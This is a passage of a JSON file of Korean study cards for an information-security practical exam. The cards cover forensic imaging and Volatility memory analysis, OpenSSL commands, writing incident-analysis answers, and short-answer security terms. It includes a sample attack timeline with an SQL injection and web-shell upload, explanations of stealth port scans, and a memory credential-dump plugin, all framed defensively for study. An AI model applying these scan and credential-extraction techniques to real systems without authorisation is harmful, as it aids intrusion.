        "<strong>이미징:</strong> <code>dcfldd if=/dev/sda of=/evidence/sda.dd hash=sha256 bs=512 conv=noerror,sync</code>, 쓰기 방지(Write Blocker) 필수, 원본은 봉인. <code>dd</code>는 <code>conv=noerror,sync</code>를 빠뜨리면 오류 구간에서 크기가 어긋난다.",
        "<strong>무결성:</strong> 원본·사본 해시 동시 기록(<code>sha256sum</code>), 해시 목록을 증거와 함께 보관, 분석은 사본으로만 수행, 연계보관성 대장에 취급자·일시·장소를 기록한다.",
        "<strong>메모리 수집:</strong> <code>LiME</code>(리눅스), <code>DumpIt</code>·<code>winpmem</code>·FTK Imager(윈도우). 메모리에는 프로세스·네트워크 연결·암호화 키·악성코드 평문이 남아 <strong>가장 먼저 수집</strong>해야 한다.",
        "<strong>Volatility 실무:</strong> <code>volatility -f mem.raw imageinfo</code>(프로파일 확인) → <code>pslist</code>·<code>psscan</code>(프로세스) → <code>netscan</code>(연결) → <code>malfind</code>(주입 코드) → <code>dlllist</code>·<code>cmdline</code>·<code>hashdump</code>. Volatility 3는 <code>vol -f mem.raw windows.pslist</code> 형식.",
        "<strong>파일시스템 분석:</strong> Autopsy·TSK(<code>fls</code>·<code>icat</code>)로 삭제 파일 복구, <code>$MFT</code>·<code>$UsnJrnl</code>으로 생성·변경 이력, 슬랙·미할당 영역, 타임라인(<code>mactime</code>)으로 사건 재구성.",
        "<strong>아티팩트:</strong> 윈도우 Prefetch·Amcache·Shimcache(실행 흔적), 이벤트 로그(EVTX), 브라우저 히스토리·캐시, USB 흔적(레지스트리 USBSTOR), <code>pagefile.sys</code>·<code>hiberfil.sys</code>, 썸네일 캐시.",
        "<strong>안티포렌식 대응:</strong> 타임스탬프 불일치(<code>stat</code>의 mtime vs ctime), 로그 공백, 대량 삭제 흔적, 암호화 볼륨, 스테가노그래피 의심 파일. 여러 아티팩트를 교차 검증해 위조를 판별한다.",
        "<strong>보고서:</strong> 수집 대상·도구·절차, 해시값, 분석 결과(타임라인), 결론, 증거 목록을 기술하고 <strong>법정 제출 요건</strong>(원본성·연속성·재현성)을 충족해야 한다."
      ]
    },
    {
      "type": "content",
      "category": "crypto",
      "category_name": "암호학·인증 실무",
      "title": "OpenSSL 실무 명령 — 키·CSR·인증서·TLS 점검",
      "badge": "실기 단답·실무",
      "points": [
        "<strong>키 생성:</strong> <code>openssl genrsa -aes256 -out priv.key 2048</code>, EC는 <code>openssl ecparam -name prime256v1 -genkey -noout -out ec.key</code>. 개인키 권한은 600으로 제한한다.",
        "<strong>CSR 생성·확인:</strong> <code>openssl req -new -key priv.key -out req.csr -subj \"/C=KR/O=Example/CN=example.com\"</code>, 내용 확인 <code>openssl req -in req.csr -noout -text</code>(SAN 항목 포함 여부 필수 확인).",
        "<strong>자체서명·서명:</strong> <code>openssl req -x509 -new -key priv.key -days 365 -out cert.crt</code>, CA 서명 <code>openssl x509 -req -in req.csr -CA ca.crt -CAkey ca.key -CAcreateserial -out cert.crt -days 365</code>.",
        "<strong>인증서 확인:</strong> <code>openssl x509 -in cert.crt -noout -text</code>(Subject·Issuer·Validity·SAN·KeyUsage·BasicConstraints), 만료 확인 <code>openssl x509 -enddate -noout -in cert.crt</code>, 체인 검증 <code>openssl verify -CAfile ca.crt cert.crt</code>.",
        "<strong>TLS 연결 점검:</strong> <code>openssl s_client -connect example.com:443 -servername example.com</code>, 프로토콜 제한 <code>-tls1_2</code>, 취약 프로토콜 확인(<code>-tls1</code>·<code>-ssl3</code> 응답 여부), 인증서 체인 표시 <code>-showcerts</code>, 세션 재사용·암호 스위트 확인.",
        "<strong>암호 스위트·취약점:</strong> <code>openssl ciphers -v 'HIGH:!aNULL:!MD5'</code>, RC4·3DES·NULL·EXPORT 제거, TLS 1.0/1.1 비활성(2020년 이후 사실상 폐기), <code>nmap --script ssl-enum-ciphers -p 443 host</code>로 전수 점검.",
        "<strong>해시·무결성:</strong> <code>openssl dgst -sha256 file</code>, <code>openssl passwd -6</code>(SHA-512 해시), <code>openssl rand -base64 32</code>(세션키·salt 생성), <code>openssl enc -aes-256-cbc -pbkdf2 -salt -in f -out f.enc</code>.",
        "<strong>실무 함정:</strong> CN만 있고 SAN이 없으면 최신 브라우저가 거부하고, 개인키에 암호를 걸면 서비스 자동 시작 시 복호화 실패가 발생하며, 인증서 만료 자동 점검(30일 전 알림)이 운영 필수 항목이다."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "디지털 포렌식 & 법률",
      "title": "침해사고 분석형 서술 답안 — 로그 타임라인과 공격 재구성",
      "badge": "실기 단답·실무",
      "points": [
        "<strong>답안 구조:</strong> ① 사고 개요(일시·대상·영향) ② 침해 지표(IOC) ③ <strong>공격 단계별 타임라인</strong> ④ 공격자 행위·권한 ⑤ 유출 범위 ⑥ 대응·복구 ⑦ 재발방지. 타임라인은 반드시 '시각 — 근거 로그 — 해석' 3열로 정리한다.",
        "<strong>공격 단계 매핑(MITRE ATT&CK):</strong> 정찰(스캔) → 초기 침투(취약점·피싱) → 실행·지속성(크론·서비스 등록) → 권한 상승(SUID·커널 취약점) → 자격증명 탈취 → 내부 확산 → 유출·파괴.",
        "<strong>로그 대조:</strong> 방화벽(허용·차단 시각) → 웹 access/error(요청 라인·상태코드) → 인증 로그(4624·4625 / secure) → 프로세스·네트워크(EDR·NetFlow) → 파일 변경($MFT·audit). 시각은 <strong>KST로 통일</strong>하고 NTP 오차를 명시한다.",
        "<strong>전형적 서술 예:</strong> '09:12 외부 IP가 /bbs/board.php에 union select 요청(200) → 09:15 업로드 경로에 shell.php 생성 → 09:16 shell.php로 POST 명령 3회 → 09:18 DB 계정으로 대량 조회(5만 건) → 09:22 외부 443으로 1.2GB 전송'.",
        "<strong>영향 산정:</strong> 유출 항목·건수, 암호화 여부, 정보주체 범위, 서비스 중단 시간, 2차 피해 가능성. 개인정보라면 <strong>72시간 통지</strong>·1천 명 이상 신고 대상 여부를 함께 판단한다.",
        "<strong>대응 서술:</strong> 즉시 조치(계정 잠금·차단·격리), 증거 보존, 복구(백업 시점 확인), 신고(KISA 118·개인정보위), 정보주체 통지, 재발방지(취약점 조치·WAF 룰·권한 최소화·모니터링 강화).",
        "<strong>감점 회피:</strong> '해킹당했다'는 결론만 쓰면 0점에 가깝다. <strong>어떤 로그의 어떤 필드</strong>에서 무엇을 확인했는지 근거를 붙이고, 확인되지 않은 부분은 '추정'으로 명시해 단정하지 않는다.",
        "<strong>마무리 문장:</strong> '침입 경로는 OO 취약점이며, 동일 취약점이 잔존하는 시스템 N대에 대해 조치 완료, 재점검 결과 양호'로 끝맺으면 실무형 답안의 완성도가 올라간다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] find (-perm -4000)",
      "badge": "단답형 족보",
      "points": [
        "SetUID가 설정된 실행 바이너리를 전수 검색하여 권한 상승 취약점을 탐지하는 리눅스 명령어.",
        "<strong>출제 형태:</strong> 실기 단답: 'SetUID 파일을 찾는 명령어' 또는 'SUID 취약 파일 전수조사' 문제로 나온다.",
        "<strong>암기 팁:</strong> -perm -4000의 '-'를 빠트리면 4000과 정확히 일치하는 파일만 찾게 된다. 2>/dev/null로 권한 오류를 숨긴다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] netstat (-antp)",
      "badge": "단답형 족보",
      "points": [
        "활성 TCP/UDP 네트워크 소켓, 수신 포트, PID 및 프로세스명을 조회하는 핵심 포트 점검 명령어.",
        "<strong>출제 형태:</strong> 실기 단답: '포트·프로세스 확인 명령' 또는 '비정상 리스닝 포트 찾기' 문제.",
        "<strong>암기 팁:</strong> -a 전체, -n 숫자, -t TCP, -p PID. 최근에는 ss -antp를 쓰지만 시험은 netstat이 기준이다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] umask (027)",
      "badge": "단답형 족보",
      "points": [
        "신규 파일 생성 시 640(-rw-r-----), 디렉토리 생성 시 750(drwxr-x---) 권한을 강제 부여하는 마스크값.",
        "<strong>출제 형태:</strong> 실기 계산: umask 027일 때 파일 640, 디렉터리 750을 구하는 문제.",
        "<strong>암기 팁:</strong> 파일 666-027=640, 디렉터리 777-027=750. KISA 권고 umask는 022 또는 027이다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] chattr (+i / -i)",
      "badge": "단답형 족보",
      "points": [
        "root 사용자라도 파일을 삭제, 수정, 이름 변경할 수 없도록 속성을 불변(Immutable) 상태로 잠그는 명령어.",
        "<strong>출제 형태:</strong> 실기 단답: root도 삭제 불가하게 만드는 명령, 확인은 lsattr.",
        "<strong>암기 팁:</strong> +i 불변, +a 추가만 허용. chmod(권한)와 chattr(속성)는 다른 계층이다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] lastlog (/var/log/lastlog)",
      "badge": "단답형 족보",
      "points": [
        "시스템 내 모든 사용자의 최근 로그인 일시와 출발지 IP를 확인하는 바이너리 로그 조회 명령어.",
        "<strong>출제 형태:</strong> 실기 단답: 계정별 최근 로그인 시각·IP를 확인하는 명령과 로그 파일 경로.",
        "<strong>암기 팁:</strong> last(wtmp, 전체 이력)·who(utmp, 현재)·lastb(btmp, 실패)·lastlog(계정별 최종) 4종을 세트로 외운다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] tcpdump",
      "badge": "단답형 족보",
      "points": [
        "네트워크 인터페이스(eth0 등)를 통과하는 패킷의 헤더와 페이로드를 실시간 캡처 및 필터링하는 도구.",
        "<strong>출제 형태:</strong> 실기 단답: 특정 호스트·포트 패킷을 파일로 저장하는 명령 작성.",
        "<strong>암기 팁:</strong> -nn(이름 해석 금지), -s 0(전체 캡처), -w(저장), -r(읽기), -A(ASCII). BPF 필터는 and/or로 연결한다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] icacls",
      "badge": "단답형 족보",
      "points": [
        "윈도우 NTFS 파일 시스템에서 파일 및 폴더의 접근 제어 목록(ACL) 권한을 명령줄에서 확인·수정하는 도구.",
        "<strong>출제 형태:</strong> 실기 단답: 윈도우 NTFS ACL 확인·부여 명령(Linux chmod/chown 대응).",
        "<strong>암기 팁:</strong> /grant:r, /remove, /inheritance:r 옵션. 공유 권한과 NTFS 권한 중 더 제한적인 것이 적용된다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] distance (Snort)",
      "badge": "단답형 족보",
      "points": [
        "직전 content 패턴 매칭 끝 지점으로부터 다음 패턴을 탐색할 상대적 시작 거리를 바이트 단위로 지정하는 Snort 옵션.",
        "<strong>출제 형태:</strong> 실기 단답: content 매칭 이후 상대 위치 지정 옵션의 의미.",
        "<strong>암기 팁:</strong> offset은 패킷 시작 기준, distance는 직전 매칭 끝 기준, within은 distance 이후 탐색 범위다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] within (Snort)",
      "badge": "단답형 족보",
      "points": [
        "distance 지점부터 최대 몇 바이트 범위 안에서 다음 패턴을 찾아야 하는지 탐색 범위를 한정하는 Snort 옵션.",
        "<strong>출제 형태:</strong> 실기 단답: distance와 짝을 이루는 탐색 범위 제한 옵션.",
        "<strong>암기 팁:</strong> 'distance로 출발점, within으로 도착 범위'로 묶어 기억한다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] iptables REJECT",
      "badge": "단답형 족보",
      "points": [
        "접속 패킷을 차단할 때 송신자에게 ICMP unreachable 또는 TCP RST 거부 응답을 명시적으로 회신하는 타겟.",
        "<strong>출제 형태:</strong> 실기 단답: DROP과 REJECT의 차이, --reject-with 옵션.",
        "<strong>암기 팁:</strong> DROP은 무응답(지연), REJECT는 즉시 거부 응답(ICMP unreachable·tcp-reset)이다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "실기 단답형 용어 (웹/앱)",
      "title": "[실기 단답] PreparedStatement",
      "badge": "단답형 족보",
      "points": [
        "SQL 쿼리를 사전 컴파일하고 입력값을 파라미터로 안전하게 바인딩하여 SQL Injection을 원천 차단하는 인터페이스.",
        "<strong>출제 형태:</strong> 실기 단답: SQLi 근본 대책 키워드로 반드시 등장한다.",
        "<strong>암기 팁:</strong> '사전 컴파일 + 파라미터 바인딩'이 정답 문구. 입력 검증·이스케이프는 보조 수단이다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "실기 단답형 용어 (웹/앱)",
      "title": "[실기 단답] SameSite=Lax",
      "badge": "단답형 족보",
      "points": [
        "타 사이트에서의 안전한 GET 최상위 링크 이동만 허용하고, 외부 POST 등 비인가 요청에서 쿠키 전송을 막는 CSRF 방어 속성.",
        "<strong>출제 형태:</strong> 실기 단답: CSRF 방어를 위한 쿠키 속성 3값(Strict·Lax·None).",
        "<strong>암기 팁:</strong> Lax는 최상위 GET 이동만 허용, Strict는 외부 진입 시 로그인 풀림, None은 Secure 필수다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "실기 단답형 용어 (웹/앱)",
      "title": "[실기 단답] Strict-Transport-Security (HSTS)",
      "badge": "단답형 족보",
      "points": [
        "웹 브라우저가 평문 HTTP 연결을 일절 시도하지 않고 오직 HTTPS로만 통신하도록 강제하는 보안 헤더.",
        "<strong>출제 형태:</strong> 실기 단답: SSL Stripping 방어 헤더 이름과 max-age 설정.",
        "<strong>암기 팁:</strong> max-age=31536000; includeSubDomains; preload. 최초 평문 요청은 preload로만 막힌다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "실기 단답형 용어 (웹/앱)",
      "title": "[실기 단답] Content-Security-Policy (CSP)",
      "badge": "단답형 족보",
      "points": [
        "브라우저에서 실행 가능한 스크립트, 스타일, 이미지 등의 신뢰 출처를 지정하여 XSS 공격을 방어하는 보안 헤더.",
        "<strong>출제 형태:</strong> 실기 단답: XSS 방어 헤더와 default-src·script-src 지시자.",
        "<strong>암기 팁:</strong> unsafe-inline을 허용하면 XSS 방어 효과가 사라진다. frame-ancestors는 클릭재킹 방어다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "실기 단답형 용어 (포렌식)",
      "title": "[실기 단답] Volatility",
      "badge": "단답형 족보",
      "points": [
        "물리 RAM 메모리 덤프 파일을 파싱하여 프로세스 트리, 네트워크 소켓, 셸코드 등을 역공학 분석하는 메모리 포렌식 도구.",
        "<strong>출제 형태:</strong> 실기 단답: 메모리 덤프 분석 도구 이름과 대표 플러그인(pslist·netscan·malfind).",
        "<strong>암기 팁:</strong> 메모리는 휘발성이 가장 높아 최우선 수집 대상이다. imageinfo로 프로파일을 먼저 확인한다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "실기 단답형 용어 (보안관리)",
      "title": "[실기 단답] SBOM",
      "badge": "단답형 족보",
      "points": [
        "소프트웨어 공급망 보안을 위해 오픈소스 라이브러리, 패키지 버전, 의존성 관계를 기계 판독 가능하게 작성한 소프트웨어 자재 명세서.",
        "<strong>출제 형태:</strong> 실기 단답: 공급망 보안 요소(SPDX·CycloneDX)와 취약점 관리 연계.",
        "<strong>암기 팁:</strong> '소프트웨어 자재 명세서'가 정답 키워드. Log4j 사고 이후 의무화 논의가 확대되었다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (보안관제)",
      "title": "[실기 단답] SOAR",
      "badge": "단답형 족보",
      "points": [
        "보안 솔루션 경보를 통합하고 사전 정의된 플레이북(Playbook)에 따라 침해 대응 프로세스를 자동 오케스트레이션하는 관제 기술.",
        "<strong>출제 형태:</strong> 실기 단답: SIEM·SOAR·EDR의 역할 차이 구분.",
        "<strong>암기 팁:</strong> SIEM=수집·상관분석, SOAR=플레이북 자동화, EDR=단말 행위 탐지·격리. 세 글자 약어의 역할을 구분한다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] EDR",
      "badge": "단답형 족보",
      "points": [
        "단말기(엔드포인트)의 프로세스 생성, 파일 변경, 네트워크 연결 행위를 실시간 모니터링하여 침해를 탐지·격리하는 솔루션.",
        "<strong>출제 형태:</strong> 실기 단답: 단말 위협 탐지·대응 솔루션의 기능 3가지.",
        "<strong>암기 팁:</strong> 행위 모니터링·탐지·격리·롤백. 백신(시그니처)과 달리 행위 기반이라는 점이 핵심이다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] SPAN (Port Mirroring)",
      "badge": "단답형 족보",
      "points": [
        "스위치 포트나 VLAN의 패킷을 네트워크 분석 장비(IDS, Wireshark)가 연결된 특정 모니터링 포트로 복제하는 기능.",
        "<strong>출제 형태:</strong> 실기 단답: 스위치 환경에서 IDS가 패킷을 보는 방법.",
        "<strong>암기 팁:</strong> 미러링 포트·TAP. 허브 환경이 아니면 스니핑이 불가능하므로 SPAN이 필요하다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "실기 단답형 용어 (보안관리)",
      "title": "[실기 단답] MITRE ATT&CK",
      "badge": "단답형 족보",
      "points": [
        "실제 사이버 공격자의 공격 전술(Tactics), 기술(Techniques), 절차(Procedures)를 매트릭스로 집대성한 지식 프레임워크.",
        "<strong>출제 형태:</strong> 실기 서술: 침해사고 분석 시 공격 단계를 매핑하는 프레임워크.",
        "<strong>암기 팁:</strong> 전술(Tactic, 왜) → 기술(Technique, 어떻게) → 절차(Procedure, 실제 사례) 계층 구조다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "실기 단답형 용어 (암호학)",
      "title": "[실기 단답] Perfect Forward Secrecy (PFS)",
      "badge": "단답형 족보",
      "points": [
        "서버의 장기 개인키가 유출되더라도 일회성 임시 세션키 폐기를 통해 과거 암호화 통신의 복호화를 방지하는 암호학적 특성.",
        "<strong>출제 형태:</strong> 실기 단답: ECDHE 사용 이유, 서버 키 유출 시 과거 트래픽 보호.",
        "<strong>암기 팁:</strong> 세션키를 일회성으로 생성·폐기하는 특성. RSA 키 교환은 PFS를 제공하지 않는다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] auditctl",
      "badge": "단답형 족보",
      "points": [
        "리눅스 커널 감사 서브시스템(auditd)에 특정 시스템 콜이나 중요 파일(/etc/passwd) 감시 규칙을 실시간 등록하는 도구.",
        "<strong>출제 형태:</strong> 실기 단답: 파일 감시 규칙 등록 명령(-w -p -k).",
        "<strong>암기 팁:</strong> -p wa(쓰기·속성변경), -k 키. 규칙은 /etc/audit/rules.d/에 영구 저장해야 한다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] fail2ban",
      "badge": "단답형 족보",
      "points": [
        "SSH 등에서 일정 횟수 이상 인증 실패 로그가 기록되면 방화벽(iptables)에 차단 룰을 동적으로 생성하여 무차별 대입을 막는 도구.",
        "<strong>출제 형태:</strong> 실기 단답: SSH 무차별 대입 자동 차단 도구와 연동 방화벽.",
        "<strong>암기 팁:</strong> /etc/fail2ban/jail.local의 maxretry·bantime·findtime 3개 값이 설정 핵심이다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "실기 단답형 용어 (웹/앱)",
      "title": "[실기 단답] SecureRandom",
      "badge": "단답형 족보",
      "points": [
        "선형 합동(LCG) 대신 암호학적으로 안전한 난수를 생성하여 예측 불가능한 세션 ID 및 솔트(Salt)를 발급하는 자바 클래스.",
        "<strong>출제 형태:</strong> 실기 단답: 예측 가능한 난수 사용의 위험과 안전한 난수 클래스.",
        "<strong>암기 팁:</strong> java.util.Random은 LCG로 시드 예측이 가능하다. 세션 ID·salt에는 SecureRandom을 쓴다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "실기 단답형 용어 (포렌식)",
      "title": "[실기 단답] Chain of Custody (연계보관성)",
      "badge": "단답형 족보",
      "points": [
        "디지털 증거가 압수된 순간부터 법정 제출 시까지 취급자, 보관 장소, 일시를 연속적으로 기록 증명하는 포렌식 기본 원칙.",
        "<strong>출제 형태:</strong> 실기 단답: 포렌식 5원칙 중 증거 능력과 직결되는 원칙.",
        "<strong>암기 팁:</strong> 취급자·일시·장소·이동 경로를 기록. 해시(무결성)와 함께 증거 능력의 두 축이다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "실기 단답형 용어 (웹/앱)",
      "title": "[실기 단답] Open Redirect",
      "badge": "단답형 족보",
      "points": [
        "사용자 입력 URL을 검증 없이 HTTP 302 리다이렉트 대상으로 사용하여 악성 피싱 사이트로 연결시키는 웹 취약점.",
        "<strong>출제 형태:</strong> 실기 단답: 피싱에 악용되는 리다이렉트 취약점과 대응.",
        "<strong>암기 팁:</strong> returnUrl·redirect 파라미터를 화이트리스트로 검증. 302 응답의 Location 조작이 핵심이다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] Tripwire",
      "badge": "단답형 족보",
      "points": [
        "시스템 바이너리 및 설정 파일의 기준 해시값(SHA-256)을 저장해 두고 변경 여부를 감시하여 악성 변조를 탐지하는 HIDS 도구.",
        "<strong>출제 형태:</strong> 실기 단답: 파일 무결성 검사 도구와 기준선(Baseline) 개념.",
        "<strong>암기 팁:</strong> SHA-256 기준선 저장 → 주기적 재수집 → 대조·경보. AIDE는 오픈소스 대안이다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "실기 단답형 용어 (포렌식)",
      "title": "[실기 단답] Order of Volatility",
      "badge": "단답형 족보",
      "points": [
        "디지털 증거 수집 시 휘발성이 높은 순서(레지스터/캐시 -> RAM -> 네트워크 연결 -> 디스크)대로 수집해야 한다는 원칙.",
        "<strong>출제 형태:</strong> 실기 단답: 휘발성 높은 순서대로 수집하는 원칙(RFC 3227).",
        "<strong>암기 팁:</strong> 레지스터·캐시 → RAM → 네트워크 연결 → 디스크 → 원격 로그 → 백업 순."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "실기 단답형 용어 (법률)",
      "title": "[실기 단답] CISO 겸직금지",
      "badge": "단답형 족보",
      "points": [
        "자산 5조 원 이상 또는 자산 5천억 이상 ISMS 의무 대상 기업의 CISO는 정보기술(CIO) 등 타 임원 직무를 겸직할 수 없도록 한 규정.",
        "<strong>출제 형태:</strong> 실기 단답: CISO 겸직 제한의 규모 요건과 근거 법령(정보통신망법).",
        "<strong>암기 팁:</strong> 자산 5조원 이상 또는 5천억원 이상 + ISMS 의무 대상. CIO·개인정보보호책임자 겸직 제한을 함께 본다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "실기 단답형 용어 (보안관리)",
      "title": "[실기 단답] Zero Trust (Never Trust, Always Verify)",
      "badge": "단답형 족보",
      "points": [
        "내부망이라 할지라도 결코 신뢰하지 않고 모든 사용자, 기기, 세션에 대해 지속적인 인증과 최소 권한을 부여하는 보안 철학.",
        "<strong>출제 형태:</strong> 실기 서술: 경계 보안의 한계와 제로트러스트 3원칙.",
        "<strong>암기 팁:</strong> 지속 검증·최소 권한·침해 가정. 내부망도 신뢰하지 않는 것이 핵심이다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] SetUID 취약 파일 검색",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> find / -perm -4000 -type f 2>/dev/null",
        "<strong>출제 형태:</strong> 실기 단답: 'SetUID가 설정된 파일을 검색하는 명령어를 쓰시오' — 옵션 -perm -4000(또는 -04000)과 -type f를 함께 써야 정답.",
        "<strong>암기 팁:</strong> 4000=SetUID, 2000=SetGID, 1000=Sticky. -perm 앞의 '-'는 '해당 비트를 포함'이라는 의미다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] umask 022 결과",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 파일 644, 디렉터리 755",
        "<strong>출제 형태:</strong> 실기 계산 문제: umask 022일 때 생성되는 파일과 디렉터리 권한. 파일 666-022=644, 디렉터리 777-022=755.",
        "<strong>암기 팁:</strong> 파일은 실행 비트가 없으므로 666 기준, 디렉터리는 777 기준으로 계산한다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] /etc/passwd 7개 필드",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 계정명:암호(x):UID:GID:설명:홈:셸",
        "<strong>출제 형태:</strong> 실기 단답: 필드 순서와 의미, UID 0이면 root 권한이라는 점.",
        "<strong>암기 팁:</strong> 구분자는 콜론(:). 두 번째 필드가 x면 shadow 사용, 빈 값이면 암호 없는 계정이다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] PAM 제어 플래그 4종",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> required, requisite, sufficient, optional",
        "<strong>출제 형태:</strong> 실기 단답: 4개 플래그 이름과 동작 차이(특히 required와 requisite).",
        "<strong>암기 팁:</strong> required=실패해도 계속(원인 은닉), requisite=즉시 중단, sufficient=성공 시 조기 종료, optional=결과에 영향 없음."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] Tripwire / AIDE",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 파일 무결성 검사(FIM) 도구",
        "<strong>출제 형태:</strong> 실기 단답: 기준선(baseline) 대비 해시·권한 변경을 탐지하는 도구 이름과 목적.",
        "<strong>암기 팁:</strong> Tripwire는 상용 표준, AIDE는 오픈소스. '기준선'과 '해시 대조'가 정답 키워드다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] chattr +i",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 파일 불변(Immutable) 속성",
        "<strong>출제 형태:</strong> 실기 단답: root도 삭제·수정·이름변경이 불가하도록 설정하는 명령과 확인 명령(lsattr).",
        "<strong>암기 팁:</strong> +i는 불변, +a는 추가만 허용. chmod와 다른 계층(속성)이라는 점을 기억한다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] find -mtime -1",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 최근 24시간 내 수정된 파일 검색",
        "<strong>출제 형태:</strong> 실기 단답: 침해 시점 이후 변경된 파일을 찾는 명령. -mtime -1(1일 이내), +1(1일 초과).",
        "<strong>암기 팁:</strong> -mtime은 mtime(내용 변경) 기준이다. ctime은 -ctime, 접근은 -atime."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "실기 단답형 용어 (시스템)",
      "title": "[실기 단답] ps -ef / netstat -antp",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 프로세스·포트 점검",
        "<strong>출제 형태:</strong> 실기 단답: 현재 실행 중인 프로세스와 리스닝 포트를 PID·프로그램과 함께 확인하는 명령.",
        "<strong>암기 팁:</strong> -antp: a=전체, n=숫자, t=TCP, p=PID/프로그램. 최근 배포판은 ss -antp를 권장한다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] TCP 플래그 조합",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> SYN=2, ACK=16, FIN=1, RST=4, PSH=8, URG=32",
        "<strong>출제 형태:</strong> 실기 단답: 플래그별 의미와 정상 3-way(SYN → SYN+ACK → ACK) 순서.",
        "<strong>암기 팁:</strong> SYN+ACK는 18(2+16). 스텔스 스캔은 이 플래그 조합을 비정상으로 보내는 기법이다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] NULL / FIN / XMAS 스캔",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 플래그를 비정상으로 보내는 스텔스 스캔",
        "<strong>출제 형태:</strong> 실기 단답: 각 스캔이 보내는 플래그 조합(NULL=없음, FIN=FIN, XMAS=FIN+PSH+URG)과 윈도우에서 통하지 않는 이유.",
        "<strong>암기 팁:</strong> 닫힌 포트는 RST, 열린 포트는 무응답(RFC 793). 윈도우는 항상 RST를 보내 판별 불가."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] Snort 룰 액션 5종",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> alert, log, pass, drop, reject",
        "<strong>출제 형태:</strong> 실기 단답: 룰 헤더의 액션 목록과 drop이 동작하는 모드(inline/IPS).",
        "<strong>암기 팁:</strong> drop·reject는 IPS 모드에서만 유효하다. IDS 모드에서는 alert로 동작한다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] iptables 타겟",
      "badge": "단답형 족보",
      "points": [
